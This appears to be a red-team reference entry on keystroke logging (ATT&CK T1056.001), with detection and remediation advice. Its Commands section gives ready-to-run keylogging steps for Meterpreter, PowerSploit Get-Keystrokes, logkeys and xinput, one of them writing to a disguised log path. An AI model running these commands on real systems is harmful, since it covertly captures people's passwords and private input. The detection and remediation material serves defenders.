---
id: COL-KEYLOGGING
title: "Keystroke Logging"
category: collection
attack: ["T1056.001"]
platforms: ["windows", "linux"]
tags: ["keylogger", "input-capture", "meterpreter", "powersploit"]
tools: ["metasploit", "logkeys", "xinput", "powersploit"]
risk: medium
---
# Keystroke Logging

> **ATT&CK:** T1056.001 · **Category:** Collection · **Platforms:** windows, linux · **OPSEC risk:** medium

## Overview

Keylogging records the victim's keystrokes to capture credentials, passphrases and anything typed that is never stored on disk, including data entered into TLS-protected web forms (keystrokes are captured before encryption). It is a high-value collection technique used after gaining a foothold, typically targeting an interactive user session. This entry covers publicly documented tooling only (Meterpreter keyscan, PowerSploit Get-Keystrokes, logkeys, xinput) and its detection, and is strictly for authorized testing.

## Commands

```bash
# Meterpreter: migrate into the user's GUI process (by name with -N) so keystrokes route through the logger's context.
migrate -N explorer.exe
# Meterpreter: begin buffering keystrokes for the current session.
keyscan_start
# Meterpreter: print the captured keystroke buffer (keyscan_stop to end).
keyscan_dump
# PowerSploit Exfiltration module logging keystrokes (via GetAsyncKeyState) for a set duration.
Get-Keystrokes -LogPath C:\Windows\Temp\key.log -Timeout 60
# Linux keylogger reading the raw keyboard device; requires root.
sudo logkeys --start --output /var/log/.sys.log
# Enumerate input devices then stream key events for a keyboard on X11 (current user session, no root).
xinput list && xinput test <ID>
```

## Detection & OPSEC

Keylogging is moderately detectable. On Windows the SetWindowsHookEx(WH_KEYBOARD_LL) path and GetAsyncKeyState polling loops are classic EDR behavioral triggers, and PowerSploit's Get-Keystrokes is AV/AMSI-signatured and hits script-block logging (Event ID 4104). Meterpreter keyscan is in-memory but usually requires migrating into a GUI process (migrate), itself a flagged behavior and a process-access/injection signal (Sysmon Event ID 8/10). On Linux logkeys needs root and reads the raw input device, so auditd rules watching /dev/input or process creation catch it; xinput test appears as a running process and only sees X11 events for the current session. Any on-disk keystroke buffer adds file-write telemetry and is a strong IOC when found in temp/log paths.

## Remediation

Deploy EDR that detects low-level keyboard hooks and raw input-device access, and enable PowerShell script-block/AMSI logging to catch Get-Keystrokes and similar. On Linux, audit access to /dev/input/* with auditd and restrict root/physical-device access. Enforce application allowlisting (WDAC/AppLocker) so unsigned keyloggers cannot execute. Blunt the value of captured keystrokes with phishing-resistant MFA (FIDO2/WebAuthn hardware tokens, which are not replayable from typed secrets) and password managers with autofill (which bypass manual typing); treat on-screen/virtual keyboards only as a weak supplementary control. Investigate unexpected process migration into explorer.exe or other interactive-session processes.

## References

- https://attack.mitre.org/techniques/T1056/001/
- https://powersploit.readthedocs.io/en/latest/Exfiltration/Get-Keystrokes/
- https://github.com/kernc/logkeys

